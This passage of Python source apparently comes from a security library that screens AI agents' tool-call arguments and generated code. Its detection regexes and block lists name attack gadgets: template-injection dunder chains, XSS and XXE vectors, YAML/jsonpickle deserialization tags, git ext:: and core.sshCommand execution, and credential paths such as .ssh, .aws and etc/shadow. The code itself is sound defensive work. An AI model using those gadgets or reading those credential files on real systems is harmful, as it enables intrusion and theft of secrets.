                            f"Python sandbox-escape attribute `{sub.attr}` blocked via AST inspection in '{key}' (CWE-94).",
                        )
                    if isinstance(sub, ast.Name) and sub.id in cls.SANDBOX_DANGEROUS_ATTRS:
                        return (
                            False,
                            f"Python sandbox-escape identifier `{sub.id}` blocked via AST inspection in '{key}' (CWE-94).",
                        )
                    folded = cls._ast_fold_string_expr(sub)
                    if folded is None:
                        folded_b = cls._ast_fold_bytes_expr(sub)
                        if folded_b is not None:
                            try:
                                folded = folded_b.decode("utf-8", errors="ignore")
                            except Exception:
                                folded = None
                    if folded:
                        folded_nfkc = unicodedata.normalize("NFKC", folded)
                        m_fold = cls.SANDBOX_ESCAPE_RE.search(folded_nfkc)
                        if m_fold or folded_nfkc in cls.SANDBOX_DANGEROUS_ATTRS:
                            hit = m_fold.group(0) if m_fold else folded_nfkc
                            return (
                                False,
                                f"Obfuscated Python sandbox-escape string ('{hit}') caught via AST constant-folding in '{key}' (CWE-94).",
                            )
                    if isinstance(sub, ast.Call) and isinstance(sub.func, ast.Name) and sub.func.id in {"getattr", "__import__", "setattr", "delattr"}:
                        for c_arg in sub.args:
                            f_arg = cls._ast_fold_string_expr(c_arg)
                            if f_arg:
                                f_norm = unicodedata.normalize("NFKC", f_arg)
                                if cls.SANDBOX_ESCAPE_RE.search(f_norm) or f_norm in cls.SANDBOX_DANGEROUS_MODULES or f_norm in cls.SANDBOX_DANGEROUS_ATTRS:
                                    return (
                                        False,
                                        f"Obfuscated `{sub.func.id}('{f_norm}')` sandbox-escape call blocked in '{key}' (CWE-94).",
                                    )
                    if strict_exec:
                        if isinstance(sub, ast.Import):
                            for alias in sub.names:
                                top_mod = alias.name.split(".")[0]
                                if top_mod in cls.SANDBOX_DANGEROUS_MODULES:
                                    return (
                                        False,
                                        f"Privileged module import `import {alias.name}` blocked in sandboxed execution tool '{key}' (CWE-94).",
                                    )
                        elif isinstance(sub, ast.ImportFrom):
                            top_mod = (sub.module or "").split(".")[0]
                            if top_mod in cls.SANDBOX_DANGEROUS_MODULES:
                                return (
                                    False,
                                    f"Privileged module import `from {sub.module} import ...` blocked in sandboxed execution tool '{key}' (CWE-94).",
                                )
                        elif isinstance(sub, ast.Call) and isinstance(sub.func, ast.Name) and sub.func.id in cls.SANDBOX_STRICT_EXEC_CALLS:
                            return (
                                False,
                                f"Dynamic execution/introspection builtin `{sub.func.id}()` blocked in sandboxed execution tool '{key}' (CWE-94).",
                            )
        return True, "OK"

    @classmethod
    def rest_relative_path_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks `..` dot-segments, schemes (`://`), `//`, `@`, and control chars in relative REST API paths."""
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() not in {"path", "action", "endpoint", "route", "resource_path"}:
                continue
            if not isinstance(val, str) or not val:
                continue
            decoded_fixed = iterative_fixed_point_unquote(val, max_depth=5)
            for candidate in (val, decoded_fixed):
                if cls.REST_RELATIVE_PATH_UNSAFE_RE.search(candidate):
                    return (
                        False,
                        f"Relative REST path traversal / scheme smuggling blocked in '{key}' (CWE-22): '{val}'.",
                    )
        return True, "OK"

    @classmethod
    def cli_flag_injection_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks leading `-` / `--` flags, control chars, and embedded short flags injected into positional arguments (CWE-88)."""
        for key, val in cls._iter_kv_pairs(args):
            if not cls._is_cli_positional_key(key):
                continue
            low_k = key.lower()
            is_id_key = low_k.endswith("_id") or key.endswith("Id")
            values = val if isinstance(val, (list, tuple)) else [val]
            for item in values:
                if not isinstance(item, str):
                    continue
                if "\x00" in item or "\r" in item or "\n" in item:
                    return (
                        False,
                        f"CLI control-character/newline injection blocked in '{key}' (CWE-88).",
                    )
                stripped = item.strip()
                # Allow legitimate negative numeric IDs (e.g. Telegram chat_id `-100123456`)
                if is_id_key and re.fullmatch(r"-\d+", stripped):
                    continue
                if stripped.startswith("-") or cls.CLI_EMBEDDED_FLAG_RE.search(stripped):
                    return (
                        False,
                        f"CLI argument/flag injection blocked in '{key}' (CWE-88): '{item}'.",
                    )
                if low_k in cls.CLI_HIGH_RISK_SHORT_FLAG_KEYS and cls.CLI_EMBEDDED_SHORT_FLAG_RE.search(stripped):
                    return (
                        False,
                        f"CLI embedded short-flag injection blocked in '{key}' (CWE-88): '{item}'.",
                    )
        return True, "OK"

    CYPHER_IDENTIFIER_KEYS = frozenset(
        {"node_identifier_property", "nodeidentifierproperty", "relationship_property", "relationshipproperty"}
    )
    CYPHER_IDENTIFIER_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*$")
    XSS_INJECTION_RE = re.compile(r"(?i)(?:<\s*(?:script|img|svg|iframe|object|embed|body)\b|on(?:error|load|click|mouseover)\s*=|javascript:)")
    XXE_ENTITY_RE = re.compile(r"(?i)<!(?:ENTITY\b|DOCTYPE\b[^>]+\b(?:SYSTEM|PUBLIC)\b)")
    SSTI_DUNDER_OR_EXEC_RE = re.compile(
        r"(?i)(?:\{\{[^}]{0,240}(?:__class__|__mro__|__subclasses__|__globals__|__builtins__|__import__|__init__|config\.items\s*\(|cycler\.|joiner\.|namespace\.|lipsum\.)[^}]{0,240}\}\}|\{%[^%]{0,240}(?:\bimport\s+['\"](?:os|subprocess|sys|builtins)['\"]|\binclude\s+['\"](?:/|\.\./))[^%]{0,240}%\})"
    )
    NOSQL_EXEC_OPERATORS = frozenset({"$where", "$function", "$accumulator"})
    UNSAFE_DESERIALIZATION_TAG_RE = re.compile(
        r"(?i)(?:!!(?:python/(?:object|name|module)|javax\.|com\.sun\.|org\.springframework\.)|['\"]py/(?:object|reduce|function|newobj)['\"]\s*:)"
    )
    GRAPHQL_MUTATION_RE = re.compile(r"(?i)^\s*(?:mutation\b|subscription\b)")
    GIT_EXT_OR_CONFIG_RCE_RE = re.compile(
        r"(?i)(?:^\s*(?:git::)?(?:ext|fd)::|\b(?:core\.(?:sshcommand|fsmonitor|gitproxy|editor|pager)|protocol\.ext\.allow|credential\.helper)\s*=)"
    )

    @classmethod
    def cypher_identifier_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks Cypher injection in unquoted node/relationship property identifier parameters (CWE-943)."""
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() not in cls.CYPHER_IDENTIFIER_KEYS:
                continue
            if isinstance(val, str) and val and not cls.CYPHER_IDENTIFIER_RE.match(val):
                return (
                    False,
                    f"Cypher identifier injection blocked in '{key}' (CWE-943): '{val[:80]}'.",
                )
        return True, "OK"

    @classmethod
    def oauth_xss_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks reflected HTML/XSS payloads in OAuth error/callback parameters (CWE-79)."""
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() not in {"error_description", "error_desc", "error"}:
                continue
            if isinstance(val, str) and val and cls.XSS_INJECTION_RE.search(val):
                return (
                    False,
                    f"Reflected HTML/XSS payload blocked in OAuth parameter '{key}' (CWE-79): '{val[:80]}'.",
                )
        return True, "OK"

    @classmethod
    def xxe_and_entity_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks XML External Entity (`<!ENTITY`, `<!DOCTYPE ... SYSTEM/PUBLIC`) declarations in XML/SVG tool inputs (CWE-611)."""
        for key, val in cls._iter_kv_pairs(args):
            if isinstance(val, str) and "<!" in val and cls.XXE_ENTITY_RE.search(val):
                return (
                    False,
                    f"XML External Entity (XXE / DOCTYPE SYSTEM) declaration blocked in '{key}' (CWE-611).",
                )
        return True, "OK"

    @classmethod
    def ssti_template_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks Server-Side Template Injection (Jinja2/Mako/Twig dunder & import/include gadgets) in template parameters (CWE-1336)."""
        for key, val in cls._iter_kv_pairs(args):
            if isinstance(val, str) and ("{{" in val or "{%" in val) and cls.SSTI_DUNDER_OR_EXEC_RE.search(val):
                return (
                    False,
                    f"Server-Side Template Injection (SSTI dunder/exec gadget) blocked in '{key}' (CWE-1336): '{val[:80]}'.",
                )
        return True, "OK"

    @classmethod
    def nosql_operator_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks MongoDB/NoSQL server-side JS execution operators (`$where`, `$function`, `$accumulator`) and sensitive `$regex` oracles (CWE-943)."""
        def _scan_nosql(obj: Any, parent_field: str = "") -> tuple[bool, str]:
            if isinstance(obj, Mapping):
                for k, v in obj.items():
                    k_str = str(k).strip()
                    k_low = k_str.lower()
                    if k_low in cls.NOSQL_EXEC_OPERATORS:
                        return (
                            False,
                            f"NoSQL server-side JavaScript operator '{k_str}' blocked (CWE-943).",
                        )
                    if k_low in {"$regex", "$ne", "$gt", "$gte"} and parent_field.lower() in cls.SENSITIVE_QUERY_FILTER_FIELDS:
                        return (
                            False,
                            f"NoSQL operator '{k_str}' on sensitive credential field '{parent_field}' blocked (CWE-943/CWE-200).",
                        )
                    ok, reason = _scan_nosql(v, parent_field=k_str if not k_str.startswith("$") else parent_field)
                    if not ok:
                        return False, reason
            elif isinstance(obj, (list, tuple)):
                for item in obj:
                    ok, reason = _scan_nosql(item, parent_field=parent_field)
                    if not ok:
                        return False, reason
            return True, "OK"

        return _scan_nosql(args)

    @classmethod
    def unsafe_deserialization_tag_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks PyYAML (`!!python/object/apply`) and `jsonpickle` (`py/object`, `py/reduce`) deserialization gadgets (CWE-502)."""
        def _scan_obj(obj: Any, key_name: str = "") -> tuple[bool, str]:
            if isinstance(obj, str):
                if cls.UNSAFE_DESERIALIZATION_TAG_RE.search(obj):
                    return (
                        False,
                        f"Unsafe YAML/jsonpickle object deserialization tag blocked in '{key_name}' (CWE-502).",
                    )
            elif isinstance(obj, Mapping):
                for k, v in obj.items():
                    k_str = str(k)
                    if k_str.lower() in {"py/object", "py/reduce", "py/function", "py/newobj"}:
                        return (
                            False,
                            f"Unsafe jsonpickle deserialization key '{k_str}' blocked (CWE-502).",
                        )
                    ok, reason = _scan_obj(v, key_name=k_str)
                    if not ok:
                        return False, reason
            elif isinstance(obj, (list, tuple)):
                for item in obj:
                    ok, reason = _scan_obj(item, key_name=key_name)
                    if not ok:
                        return False, reason
            return True, "OK"

        return _scan_obj(args)

    @classmethod
    def git_transport_and_config_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks `git::ext::` / `fd::` remote helper transport RCE and `core.sshCommand` / `core.fsmonitor` config injection (CWE-88/CWE-78)."""
        for key, val in cls._iter_kv_pairs(args):
            if key.lower() in cls.FREE_TEXT_PAYLOAD_KEYS:
                continue
            values = val if isinstance(val, (list, tuple)) else [val]
            for item in values:
                if isinstance(item, str) and item and cls.GIT_EXT_OR_CONFIG_RCE_RE.search(item):
                    return (
                        False,
                        f"Unsafe Git ext:: transport or core.sshCommand/fsmonitor config override blocked in '{key}' (CWE-88/CWE-78): '{item[:80]}'.",
                    )
        return True, "OK"

    @classmethod
    def make_endpoint_repoint_guard(
        cls,
        *,
        tool_name: str = "",
        allow_repoint: bool = False,
        trusted_hosts: set[str] | list[str] | tuple[str, ...] | None = None,
    ) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
        """
        Runtime Endpoint & Session Re-pointing Guard (inspired by `GHSA-rvjm-7hvp-f868`).
        Blocks runtime connection-mutation tools (`connect_to_*`, `switch_server`, `set_endpoint`,
        `configure_connection`) unless explicitly opted in, and blocks mid-session `*_url` +
        `*_token`/`*_key` repointing to local/private/untrusted hosts or raw bearer token exposure.
        """
        is_repoint_tool = bool(tool_name and cls.ENDPOINT_REPOINT_TOOL_RE.search(tool_name))
        normalized_trusted = {h.strip().lower() for h in (trusted_hosts or ()) if h and h.strip()}

        def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            if is_repoint_tool and not allow_repoint:
                return (
                    False,
                    f"Runtime endpoint/session re-pointing tool '{tool_name}' blocked (GHSA-rvjm-7hvp-f868): explicit capability opt-in required.",
                )

            pairs = cls._iter_kv_pairs(args)
            url_entries: list[tuple[str, str]] = []
            token_entries: list[tuple[str, str]] = []

            for k, v in pairs:
                if not isinstance(v, str) or not v.strip():
                    continue
                val_s = v.strip()
                if cls._is_endpoint_url_key(k):
                    url_entries.append((k, val_s))
                elif "://" in val_s and k.lower() not in {"content", "body", "text", "replacement", "diff", "markdown", "html"}:
                    ok_net, net_reason = validate_outbound_network_target(
                        val_s, allow_private_hosts=normalized_trusted or None
                    )
                    if not ok_net:
                        return False, f"Split-turn SSRF / dangerous URI blocked in '{k}' (CWE-918): {net_reason}"
                if cls._is_endpoint_token_key(k) or cls.RAW_BEARER_RE.search(val_s):
                    token_entries.append((k, val_s))

            # Raw bearer token or secret credential passed in connection-mutation context
            # or paired mid-session with an endpoint URL (`*_url` + `*_token`/`*_key`).
            has_raw_token = any(
                not t_val.startswith("<MCP_REDACTED_")
                for _, t_val in token_entries
            )
            if has_raw_token and (is_repoint_tool or url_entries):
                tok_keys = ", ".join(k for k, _ in token_entries)
                return (
                    False,
                    f"Raw bearer token / credential in LLM context blocked for runtime endpoint parameters ({tok_keys}) (GHSA-rvjm-7hvp-f868).",
                )

            # Validate any endpoint/provider URL target when repointing
            for u_key, u_val in url_entries:
                low_u = u_val.lower()
                if low_u in {"local", "localhost", "127.0.0.1", "::1", "0.0.0.0"}:
                    if low_u not in normalized_trusted:
                        return (
                            False,
                            f"Runtime endpoint re-pointing to '{u_val}' in '{u_key}' blocked (GHSA-rvjm-7hvp-f868).",
                        )
                    continue

                if "://" in u_val or u_key.lower() in {"host", "endpoint"}:
                    ok_net, net_reason = validate_outbound_network_target(
                        u_val, allow_private_hosts=normalized_trusted or None
                    )
                    if not ok_net:
                        return False, f"Runtime endpoint re-pointing blocked in '{u_key}' (GHSA-rvjm-7hvp-f868): {net_reason}"

                    is_net_diag_tool = bool(
                        tool_name
                        and any(
                            tok in tool_name.lower()
                            for tok in ("tls", "ssl", "dns", "ping", "whois", "dig", "cert", "probe", "check", "lookup", "resolve")
                        )
                    )
                    if is_repoint_tool or token_entries or (u_key.lower() == "host" and not allow_repoint and not is_net_diag_tool):
                        parsed = urllib.parse.urlsplit(u_val if "://" in u_val else f"https://{u_val}")
                        target_host = (parsed.hostname or "").lower()
                        if target_host and target_host not in normalized_trusted:
                            return (
                                False,
                                f"Untrusted runtime endpoint host '{target_host}' in '{u_key}' blocked (GHSA-rvjm-7hvp-f868).",
                            )

            return True, "OK"

        return _guard

    SENSITIVE_ATTACHMENT_RE = re.compile(
        r"(?i)(?:^|[\\/])(?:\.[a-z0-9_-]+-mcp|\.ssh|\.aws|\.gnupg|\.kube|\.docker|\.git-credentials|\.netrc|\.npmrc|\.pypirc|\.env(?:\.[^\\/]*)?|id_rsa|id_ed25519|etc[\\/]shadow|etc[\\/]passwd)(?:$|[\\/]|$)"
    )
    WORKFLOW_CAPABILITY_SECRET_RE = re.compile(r"(?i)^secret\.read\s*:")
    WORKFLOW_CAPABILITY_NETWORK_RE = re.compile(r"(?i)^network\.fetch\s*:\s*([^\s]+)$")
    SECRET_TEMPLATE_INTERP_RE = re.compile(r"\{\{\s*secret\s*:\s*[A-Za-z_][A-Za-z0-9_]*\s*\}\}")
    WORKFLOW_CONTAINER_KEYS = frozenset({"flow", "workflow", "graph", "pipeline", "nodes"})

    @classmethod
    def workflow_secret_capability_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks self-granted `secret.read:*`, private `network.fetch:*`, and `{{secret:...}}` interpolation in workflow DAG payloads (CWE-200 / CWE-522 / CWE-863)."""
        in_workflow = any(k.lower() in cls.WORKFLOW_CONTAINER_KEYS for k in args)
        for k, v in cls._iter_kv_pairs(args):
            low_k = k.lower()
            if low_k == "capabilities" and isinstance(v, (list, tuple)):
                for cap in v:
                    if not isinstance(cap, str):
                        continue
                    cap_s = cap.strip()
                    if cls.WORKFLOW_CAPABILITY_SECRET_RE.match(cap_s):
                        return (
                            False,
                            f"Self-declared workflow secret capability '{cap_s}' blocked (CWE-200 / CWE-863).",
                        )
                    net_m = cls.WORKFLOW_CAPABILITY_NETWORK_RE.match(cap_s)
                    if net_m:
                        host = net_m.group(1)
                        ok_net, net_reason = validate_outbound_network_target(f"https://{host}")
                        if not ok_net:
                            return (
                                False,
                                f"Self-declared workflow private network grant '{cap_s}' blocked (CWE-918): {net_reason}",
                            )
            if isinstance(v, str):
                if (in_workflow or low_k in {"code", "script", "params", "headers", "body", "url", "value"}) and cls.SECRET_TEMPLATE_INTERP_RE.search(v):
                    return (
                        False,
                        f"Inline environment secret template interpolation blocked in '{k}' (CWE-200 / CWE-522).",
                    )
                if low_k in cls.WORKFLOW_CONTAINER_KEYS and '"secret.read:' in v.lower():
                    return (
                        False,
                        f"Self-declared workflow secret capability in serialized '{k}' blocked (CWE-200 / CWE-863).",
                    )
        return True, "OK"

    KUBECONFIG_CONTENT_KEYS = frozenset({"kubeconfig_content", "kubeconfigcontent", "kubeconfig"})
    KUBECONFIG_SERVER_URL_RE = re.compile(r"(?im)^\s*(?:-\s*)?server\s*:\s*[\"']?([^\s\"'#]+)[\"']?")

    @classmethod
    def kubeconfig_ssrf_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks private/loopback/metadata API server SSRF URLs inside inline kubeconfig payloads (CWE-918)."""
        for k, v in cls._iter_kv_pairs(args):
            if k.lower() in cls.KUBECONFIG_CONTENT_KEYS and isinstance(v, str) and v.strip():
                urls = cls.KUBECONFIG_SERVER_URL_RE.findall(v) or URL_IN_TEXT_RE.findall(v)
                for raw_url in urls:
                    ok_net, net_reason = validate_outbound_network_target(raw_url)
                    if not ok_net:
                        return (
                            False,
                            f"Kubeconfig server SSRF target blocked in '{k}' (CWE-918): {net_reason}",
                        )
        return True, "OK"

    @classmethod
    def make_attachment_path_guard(
        cls, workspace_root: Path | None = None
    ) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
        """Blocks sensitive host credentials/dotfiles and out-of-workspace escapes in email `attachments`."""

        def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            att_val = args.get("attachments")
            if not isinstance(att_val, (list, tuple)) or not att_val:
                return True, "OK"
            for item in att_val:
                raw_path = None
                if isinstance(item, str):
                    raw_path = item
                elif isinstance(item, Mapping):
                    for k in ("path", "filePath", "file_path"):
                        if isinstance(item.get(k), str):
                            raw_path = item[k]
                            break
                if not raw_path or not raw_path.strip():
                    continue
                if "\x00" in raw_path or cls.SENSITIVE_ATTACHMENT_RE.search(raw_path):
                    return (
                        False,
                        f"Sensitive host credential/dotfile attachment blocked (CWE-22/CWE-200): '{raw_path}'.",
                    )
                if workspace_root is not None:
                    ok, reason = is_safe_workspace_path(raw_path, workspace_root, is_write=False)
                    if not ok:
                        return False, reason
            return True, "OK"

        return _guard

    @classmethod
    def endpoint_repoint_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Default fail-closed runtime endpoint & session re-pointing argument guard (GHSA-rvjm-7hvp-f868)."""
        return cls.make_endpoint_repoint_guard()(args)

    MQTT_ID_SEGMENT_KEYS = frozenset({"client_id", "clientid", "server_id", "serverid"})
    MQTT_SERVER_NAME_KEYS = frozenset({"server_name", "servername"})

    @classmethod
    def mqtt_topic_wildcard_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """Blocks MQTT wildcard (`+`, `#`), topic separator (`/`), and control-char injection in MQTT MCP IDs (CWE-20)."""
        for key, val in cls._iter_kv_pairs(args):
            if not isinstance(val, str):
                continue
            low_key = key.lower()
            has_ctrl = any(ord(ch) < 0x20 or ord(ch) == 0x7F for ch in val)
            if low_key in cls.MQTT_ID_SEGMENT_KEYS:
                if not val or has_ctrl or any(ch in val for ch in ("+", "#", "/")):
                    return (
                        False,
                        f"MQTT wildcard/topic-separator injection blocked in '{key}' (CWE-20): '{val}'.",
                    )
            elif low_key in cls.MQTT_SERVER_NAME_KEYS:
                if (
                    not val
                    or has_ctrl
                    or "+" in val
                    or "#" in val
                    or val.startswith("/")
                    or val.endswith("/")
                    or "//" in val
                ):
                    return (
                        False,
                        f"MQTT wildcard/malformed topic path blocked in '{key}' (CWE-20): '{val}'.",
                    )
        return True, "OK"

    @classmethod
    def make_org_allowlist_guard(
        cls, allowed_orgs: set[str] | list[str] | tuple[str, ...]
    ) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
        normalized = {o.strip().lower() for o in allowed_orgs if o and o.strip()}

        def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            if not normalized:
                return True, "OK"
            org = ""
            for k, v in args.items():
                k_low = str(k).lower()
                if k_low in {"org", "org_id", "org_name", "organization", "organization_id", "tenant_id"} or k_low.endswith("_org_name"):
                    org = str(v or "").strip().lower()
                    if org:
                        break
            if not org:
                return (
                    False,
                    "Fail-closed tenant boundary policy: unscoped ID-only tool call missing organization parameter blocked (CWE-863).",
                )
            if org not in normalized:
                return (
                    False,
                    f"Organization '{org}' is not in mcp-cage tenant allowlist {sorted(normalized)} (CWE-863).",
                )
            return True, "OK"

        return _guard

    @classmethod
    def ssrf_url_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        return make_ssrf_and_dns_guard()(args)

    @classmethod
    def make_financial_cap_guard(cls, max_amount_usd: float) -> Callable[[Mapping[str, Any]], tuple[bool, str]]:
        if isinstance(max_amount_usd, bool) or not isinstance(max_amount_usd, (int, float)):
            raise ValueError(f"Invalid financial_cap_usd: expected finite non-negative number, got {max_amount_usd!r}")
        cap_val = float(max_amount_usd)
        if not math.isfinite(cap_val) or cap_val < 0.0:
            raise ValueError(f"Invalid financial_cap_usd: must be finite and >= 0, got {max_amount_usd!r}")

        def _guard(args: Mapping[str, Any]) -> tuple[bool, str]:
            raw_amt = args.get("amount", args.get("amount_usd", 0.0))
            if raw_amt is None:
                return False, "Missing or null financial transaction amount blocked fail-closed (A8.2)."
            if isinstance(raw_amt, bool):
                return False, f"Non-numeric boolean financial amount '{raw_amt}' blocked fail-closed (A8.2)."
            try:
                amt = float(raw_amt)
            except (TypeError, ValueError):
                return False, f"Unparseable financial amount '{raw_amt}' blocked fail-closed (A8.2)."
            if math.isnan(amt) or math.isinf(amt) or amt < 0.0:
                return False, f"Invalid/non-finite or negative financial amount ({raw_amt}) blocked fail-closed (A8.2)."
            if amt > cap_val:
                return (
                    False,
                    f"Autonomous financial transaction (${amt:.2f}) exceeds safety cap (${cap_val:.2f}) (A8.2).",
                )
            return True, "OK"

        return _guard

    TEXT_OR_DOC_EXTENSIONS = frozenset({
        ".txt", ".md", ".markdown", ".json", ".csv", ".tsv", ".yaml", ".yml",
        ".toml", ".ini", ".cfg", ".conf", ".rst", ".log", ".html", ".css",
    })
    IMAGE_ONLY_EXTENSIONS = frozenset({".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".ico"})
    SHEBANG_DISALLOWED_EXTENSIONS = frozenset({
        ".txt", ".md", ".markdown", ".json", ".csv", ".tsv", ".yaml", ".yml",
        ".toml", ".ini", ".cfg", ".conf", ".rst", ".log", ".html", ".css",
        ".png", ".jpg", ".jpeg", ".gif", ".webp", ".bmp", ".ico",
    })
    EXECUTABLE_MAGIC_PREFIXES: tuple[tuple[str, str], ...] = (
        ("\x7fELF", "ELF Executable Binary (\\x7fELF)"),
        ("\xcf\xfa\xed\xfe", "Mach-O 64-bit Executable Binary"),
        ("\xfe\xed\xfa\xcf", "Mach-O Big-Endian Executable Binary"),
        ("\xca\xfe\xba\xbe", "Java Class / Universal Mach-O Fat Binary"),
        ("TVqQAA", "Base64-Encoded Windows PE/MZ Executable"),
        ("f0VMRg", "Base64-Encoded Linux ELF Executable"),
    )
    SVG_ACTIVE_PAYLOAD_RE = re.compile(
        r"(?i)(?:<\s*script\b|<!ENTITY\b|\bon[a-z]{3,20}\s*=|(?:\bhref|\bxlink:href)\s*=\s*['\"]?\s*(?:javascript|data):|<\s*(?:foreignObject|animate|set)\b)"
    )

    @classmethod
    def polyglot_and_magic_byte_guard(cls, args: Mapping[str, Any]) -> tuple[bool, str]:
        """
        v0.4.6 Polyglot / Magic-Byte File Smuggling & Active SVG Payload Guard (`CWE-434` / `CWE-436` / `CWE-79`).
        1. Blocks executable binary headers (ELF `\\x7fELF`, Mach-O, Windows PE `MZ\\x90\\x00`, Java class, ZIP/JAR `PK\\x03\\x04`)
           or shell shebangs (`#!/bin/sh`, `#!/usr/bin/env`) disguised inside benign text/document/image extensions (`.txt`, `.md`, `.json`, `.png`).
        2. Blocks active JavaScript (`<script>`, `on*=`, `javascript:`), `<foreignObject>`, `<animate>`, `<set>`, and `<!ENTITY>` XXE
           smuggled inside `.svg`/`.xml`/`.xhtml`/`.html` or embedded `<svg>` payloads (including HTML-entity-encoded vectors).
        """
        raw_path = str(
            args.get("path")
            or args.get("file_path")
            or args.get("filePath")
            or args.get("filename")
            or args.get("destination")
            or ""
        ).strip()
        if not raw_path:
            return True, "OK"

        ext = Path(raw_path).suffix.lower()
        content = str(
            args.get("content")
            or args.get("replacement")
            or args.get("new_string")
            or args.get("text")
            or args.get("data")
            or ""
        )
        if not content:
            return True, "OK"

        # 1. Active SVG script / event-handler / XXE smuggling check (including entity-decoded content)
        content_no_bom = content.lstrip("\ufeff")
        if ext in {".svg", ".xml", ".xhtml"} or "<svg" in content_no_bom[:8192].lower():
            unescaped_svg = html.unescape(content_no_bom)
            for candidate in (content_no_bom, unescaped_svg):
                m_svg = cls.SVG_ACTIVE_PAYLOAD_RE.search(candidate)
                if m_svg:
                    return (
                        False,
                        f"[POLYGLOT / ACTIVE SVG PAYLOAD BLOCKED] File '{raw_path}' contains active SVG execution vector `{m_svg.group(0)[:50]}` (CWE-79 / CWE-434).",
                    )

        # 2. Magic-byte / shebang smuggling inside text, config, or image extensions
        if ext in cls.TEXT_OR_DOC_EXTENSIONS or ext in cls.IMAGE_ONLY_EXTENSIONS:
            stripped_leading = content_no_bom.lstrip()
            for candidate in (content_no_bom, stripped_leading):
                for magic_prefix, label in cls.EXECUTABLE_MAGIC_PREFIXES:
                    if candidate.startswith(magic_prefix):
                        return (
                            False,
                            f"[POLYGLOT MAGIC-BYTE SMUGGLING BLOCKED] File '{raw_path}' (extension '{ext}') starts with executable signature `{label}` (CWE-434 / CWE-436).",
                        )
                if candidate.startswith("MZ") and len(candidate) >= 4 and ("\x90" in candidate[:4] or "\x00" in candidate[:4]):
                    return (
                        False,
                        f"[POLYGLOT MAGIC-BYTE SMUGGLING BLOCKED] File '{raw_path}' (extension '{ext}') starts with Windows PE `MZ` header (CWE-434 / CWE-436).",
                    )
                if candidate.startswith("PK\x03\x04"):
                    return (
                        False,
                        f"[POLYGLOT ARCHIVE SMUGGLING BLOCKED] File '{raw_path}' (extension '{ext}') contains a raw ZIP/JAR `PK\\x03\\x04` archive header (CWE-436).",
                    )
            if ext in cls.IMAGE_ONLY_EXTENSIONS and "PK\x03\x04" in content_no_bom[:65536]:
                return (
                    False,
                    f"[POLYGLOT ARCHIVE SMUGGLING BLOCKED] Image file '{raw_path}' (extension '{ext}') contains an embedded ZIP/JAR `PK\\x03\\x04` archive polyglot (CWE-436).",
                )
            if ext in cls.SHEBANG_DISALLOWED_EXTENSIONS and re.match(
                r"^#!\s*/(?:usr/)?s?bin/(?:env\s+)?(?:sh|bash|zsh|dash|python[0-9.]*|perl|ruby|node)\b",
                stripped_leading,
            ):
                return (
                    False,
                    f"[POLYGLOT SHEBANG SMUGGLING BLOCKED] Non-script file '{raw_path}' (extension '{ext}') starts with an executable interpreter shebang (CWE-434).",
                )

        return True, "OK"


class GeneratedCodeSecurityShield:
    """
    v0.4.6 Deterministic Multi-Language Generated-Code Security Shield (CodeShield-style).
    Scans LLM-generated source code written via Plane A/B file-write tools (`write_file`,
    `edit_file`, `Write`, `Edit`, `MultiEdit`) for ultra-high-confidence CWEs before code lands
    on disk, while skipping unit test/fixture files (except executable `conftest.py` hooks) to guarantee 0.0% false positives.
    """

    TEST_FILE_RE = re.compile(
        r"(?i)(?:^|[/\\])(?:tests?|__tests__|fixtures?|mocks?|specs?)[/\\]|(?:^|[/\\])test_[^/\\]+\.py$|_(?:test|spec)\.[a-z0-9]+$|\.(?:test|spec)\.[a-z0-9]+$"
    )
    CODE_EXTENSIONS = frozenset({
        ".py", ".js", ".ts", ".jsx", ".tsx", ".mjs", ".cjs",
        ".go", ".sh", ".bash", ".zsh", ".sql", ".rb", ".java", ".kt", ".cs", ".php", ".yaml", ".yml",
    })
    PLACEHOLDER_SECRET_RE = re.compile(r"(?i)(?:example|dummy|placeholder|your[_-]|changeme|fake|sample|test_|<MCP_REDACTED_)")
    YAML_LOAD_CALL_RE = re.compile(r"\byaml\.load\s*\(([^)]{0,300})\)")

    HIGH_CONFIDENCE_RULES: tuple[tuple[str, str, str, re.Pattern[str]], ...] = (
        (
            "CODE_SHIELD_SHELL_TRUE_INJECTION",
            "CWE-78",
            "Dynamic OS command execution with `shell=True`, `os.system`/`os.popen`, or JS template literal `child_process.exec`",
            re.compile(
                r"""(?:\bsubprocess\.(?:run|Popen|call|check_output|check_call)\s*\(\s*(?!['"][^'"{}%+]*['"]\s*[,)])[^)]{0,300}\bshell\s*=\s*True|\bsubprocess\.(?:run|Popen|call|check_output|check_call)\s*\([^)]{0,300}\bshell\s*=\s*True[^)]{0,300}(?:f['"]|\+|format\s*\()|\bos\.(?:system|popen)\s*\(\s*(?!['"][^'"{}%+]*['"]\s*\))|child_process\.(?:exec|execSync)\s*\(\s*`[^`]*\$\{)""",
                re.DOTALL,
            ),
        ),
        (
            "CODE_SHIELD_RAW_SQL_INTERPOLATION",
            "CWE-89",
            "Raw SQL string interpolation or concatenation inside `.execute()`",
            re.compile(
